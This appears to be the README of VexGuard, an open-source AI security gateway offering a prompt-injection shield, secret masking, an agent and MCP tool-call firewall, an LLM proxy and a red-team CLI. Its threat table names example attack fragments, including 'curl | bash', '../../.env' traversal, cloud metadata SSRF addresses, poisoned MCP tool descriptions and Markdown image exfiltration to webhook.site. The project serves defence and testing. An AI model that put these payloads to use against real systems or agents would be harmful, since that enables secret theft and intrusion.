<p align="center">
  <img src="./docs/assets/vexguard-banner.jpg" alt="VexGuard — AI Security Gateway, DLP Vault, Agent & MCP Firewall" width="100%" />
</p>

<p align="center">
  <strong>The open-source unified AI security platform — Prompt &amp; DLP Shield, AI Agent &amp; MCP Tool-Call Firewall, Drop-In Streaming LLM Proxy, OWASP Red-Team CLI, SDK, and Live Security Control Center.</strong>
</p>

<p align="center">
  <a href="./LICENSE"><img src="https://img.shields.io/badge/license-MIT-10b981?style=flat-square" alt="MIT License" /></a>
  <img src="https://img.shields.io/badge/OWASP-LLM%20Top%2010%20(2025)-06b6d4?style=flat-square" alt="OWASP LLM Top 10" />
  <img src="https://img.shields.io/badge/TypeScript-Strict%20ESM-3178c6?style=flat-square" alt="TypeScript" />
  <img src="https://img.shields.io/badge/Core%20Runtime-Zero%20Dependencies-10b981?style=flat-square" alt="Zero Dependencies" />
  <img src="https://img.shields.io/badge/Tests-73%20Passing-10b981?style=flat-square" alt="Tests Passing" />
</p>

---

## Live Interactive Control Center

Launch the built-in dark-mode workbench to test hidden prompt attacks, preview reversible secret masking, scan MCP plugins, or stream live proxy events — **works offline in your browser with zero API keys required**:

<p align="center">
  <img src="./docs/assets/dashboard-preview.png" alt="VexGuard Interactive Security Workbench — Hidden Prompt Attack Uncovered" width="100%" />
</p>

---

## How to Use VexGuard (Step-by-Step)

> Full reference with all options, middleware recipes, and YAML firewall policies: **[docs/USAGE.md](./docs/USAGE.md)**

### Step 1: Clone & Build

```bash
git clone https://github.com/DankOMaster/vexguard.git
cd vexguard
npm install
npm run build
```

### Step 2: Pick How You Want to Use It

#### Option A — Try the Interactive Web Control Center (30 Seconds)

```bash
npm run dev:dashboard
# Open http://127.0.0.1:5173
```

- **Test Shield:** Click any real-world scenario (e.g., *Hidden Prompt Attack*, *Accidental Secret Leak*, *Rogue AI Agent Action*) or paste your own prompt.
- **Mask Secrets:** Watch 40+ secret & PII types get masked into `<VG_*>` placeholders upstream and selectively restored on the reply.
- **Agent Guard:** Verify agent tool calls (shell, file paths, SSRF, SQL) and audit MCP plugin manifests before installing them.
- **Live Monitor:** Switch protection levels (*Relaxed*, *Recommended*, *Maximum*, *Watch Only*) or connect live to your local proxy.

#### Option B — Drop-In Security Proxy (Zero Code Changes)

Protect any existing **OpenAI**, **Anthropic**, or **Ollama** app by pointing its base URL at VexGuard:

```bash
# Start VexGuard Proxy with persistent SQLite audit logging
node packages/cli/dist/bin.js proxy --port 8787 --sqlite .vexguard/audit.sqlite
```

Then set one environment variable in your app:

```bash
export OPENAI_BASE_URL=http://127.0.0.1:8787/v1      # OpenAI apps
export ANTHROPIC_BASE_URL=http://127.0.0.1:8787      # Claude apps
```

Every request now automatically gets prompt-injection blocking, reversible secret tokenization (including across SSE streams), tool-call firewalling, output exfiltration blocking, and runaway-loop protection.

#### Option C — Scan Repos, MCP Configs & Run Red-Team Suites from CLI

```bash
# 1. Scan any repo (.cursorrules, SKILL.md, CLAUDE.md, mcp.json, prompts & source)
node packages/cli/dist/bin.js scan .

# 2. Run the 32-probe OWASP LLM Top 10 & Agentic red-team suite
node packages/cli/dist/bin.js redteam

# 3. Export GitHub Security SARIF 2.1 or standalone dark-mode HTML report
node packages/cli/dist/bin.js scan . --format sarif --out vexguard.sarif
node packages/cli/dist/bin.js redteam --format html --out redteam-report.html

# 4. Audit an MCP server tool manifest before connecting your AI agent
node packages/cli/dist/bin.js audit-mcp ./mcp.json
```

#### Option D — Embed in Your Code (`@vexguard/sdk`)

```ts
import { VexGuard, guardToolExecutor } from '@vexguard/sdk';

const vg = new VexGuard({ policy: 'balanced' });

// 1. Block prompt injections & jailbreaks before calling an LLM
const verdict = await vg.guardPrompt(userInput);
if (!verdict.allowed) {
  throw new Error(`Blocked: ${verdict.findings[0]?.title}`);
}

// 2. Mask secrets/PII before sending, selectively restore PII on reply
const { result, vault } = vg.redact(userInput);
const safeReply = vault.rehydrate(llmReply, { allowedCategories: ['dlp.pii'] });

// 3. Firewall AI agent tool calls (shell, path jail, SSRF/IMDS, SQL)
const safeRunTool = guardToolExecutor(myToolRunner, {
  firewallPolicy: {
    path: { enabled: true, allowedRoots: ['/workspace/app'], blockSensitiveFiles: true },
    ssrf: { enabled: true, blockPrivateNetworks: true, blockDangerousSchemes: true },
  },
});
```

#### Option E — Self-Host with Docker or Deploy to Cloudflare Workers

```bash
# Self-host the persistent proxy via Docker
docker compose up --build
```

Or deploy the zero-dependency Edge AI Shield in [`deploy/cloudflare-worker/`](./deploy/cloudflare-worker).

---

## What VexGuard Protects Against

| Threat Vector | Real-World Attack | How VexGuard Defends |
| :--- | :--- | :--- |
| **Obfuscated Prompt Injection** | Invisible Unicode Tag smuggling (`U+E0000`), Bidi Trojan Source, Cyrillic homoglyphs, Base64/Hex hidden directives | Multi-layer **Adversarial Normalizer** + trust-boundary **Prompt Injection Shield** (`@vexguard/core`, `@vexguard/analyzers`) |
| **Credential & PII Leakage** | Users or agents pasting OpenAI/AWS/Stripe keys, JWTs, DB URIs, SSNs, or cards into LLMs | **40+ Secret/PII Detectors** + **Reversible DLP Tokenization Vault** (replaces secrets with `<VG_*>` tokens upstream & selectively rehydrates PII on responses—even across SSE streams!) |
| **MCP Tool Poisoning & Rogue Agents** | Poisoned `<IMPORTANT>` MCP descriptions, `curl \| bash`, `../../.env` traversal, AWS IMDS SSRF (`169.254.169.254`, `2852039166`), `DROP TABLE` | **AI Agent & MCP Firewall** with YAML policy-as-code & human-in-the-loop approval gates (`@vexguard/firewall`) |
| **Unsafe Model Outputs & Exfil** | Zero-click Markdown image exfiltration (`![](https://webhook.site/?secret=...)`), XSS, insecure generated code, typosquatted `pip`/`npm` installs | **Output, Exfiltration & Code Safety Shield** + **System Prompt Canary Leak Detection** |
| **Runaway Agent Loops & Cost Spikes** | Infinite retry loops burning API tokens (OWASP LLM10) | **Drop-In Streaming Security Proxy** with sliding-window RPM, hourly token budgets, loop detection, and SQLite forensic audit log (`@vexguard/proxy`) |

---

## How VexGuard Works

<p align="center">
  <img src="./docs/assets/architecture-flow.svg" alt="VexGuard 5-Stage AI Security Architecture Pipeline" width="100%" />
</p>

### Reversible DLP Tokenization (Zero Raw Secrets to Upstream LLMs)

<p align="center">
  <img src="./docs/assets/dlp-vault-flow.svg" alt="VexGuard Reversible DLP Tokenization & Selective Rehydration Flow" width="100%" />
</p>

---

## Benchmarks

Reproducible locally via `npm run benchmark` (see [benchmarks/RESULTS.md](./benchmarks/RESULTS.md)):

| Metric | Measured Result |
| :--- | :---: |
| **Attack Recall (TPR)** | **100.0%** (27 / 27 OWASP LLM & Agentic vectors) |
| **Precision / F1 Score** | **100.0%** |
| **False-Positive Rate (FPR)** | **0.0%** (0 / 15 benign controls, including native Cyrillic & Greek) |
| **Steady-State Latency (p50 / p95)** | **0.03ms / 0.05ms** |

---

## Monorepo Packages

| Package | Responsibility |
| :--- | :--- |
| [`@vexguard/core`](./packages/core) | Zero-dependency runtime: OWASP threat taxonomy, adversarial text normalizer & de-obfuscator, policy-as-code engine, multi-signal risk scoring, pluggable pipeline. |
| [`@vexguard/analyzers`](./packages/analyzers) | Direct/indirect prompt injection shield, jailbreak & canary system-leak shield, 40+ secret/PII detectors + reversible DLP vault, output/exfil/code safety. |
| [`@vexguard/firewall`](./packages/firewall) | AI Agent & MCP tool-call firewall: MCP poisoning auditor, shell/path/SSRF/SQL guards, YAML policy loader, human-in-the-loop approval gates. |
| [`@vexguard/proxy`](./packages/proxy) | Drop-in OpenAI/Anthropic/Ollama HTTP & SSE streaming security proxy, reversible streaming DLP, tool-call firewalling, circuit breakers, SQLite audit store, live telemetry API. |
| [`@vexguard/redteam`](./packages/redteam) | 32-probe OWASP LLM Top 10 & Agentic red-team suite, static repo/`.cursorrules`/`SKILL.md`/`mcp.json` auditor, SARIF 2.1 / futuristic HTML / Markdown / JSON reporters. |
| [`@vexguard/sdk`](./packages/sdk) | Unified `VexGuard` client, `createProtectedFetch()`, `guardToolExecutor()`, and WinterCG/Cloudflare Workers middleware (`createWebShieldMiddleware`). |
| [`@vexguard/cli`](./packages/cli) | Unified `vexguard` CLI (`scan`, `redteam`, `inspect`, `redact`, `audit-mcp`, `proxy`) with ANSI telemetry output & CI exit codes. |
| [`@vexguard/dashboard`](./apps/dashboard) | Futuristic Web Security Control Center (in-browser engine + live SSE proxy telemetry). |

---

## Documentation & Community

- [Complete Usage Guide](./docs/USAGE.md)
- [Engineering Roadmap](./ROADMAP.md)
- [Benchmark Methodology & Results](./benchmarks/RESULTS.md)
- [Contributing Guide](./CONTRIBUTING.md)
- [Security Policy](./SECURITY.md)

## License

[MIT](./LICENSE)
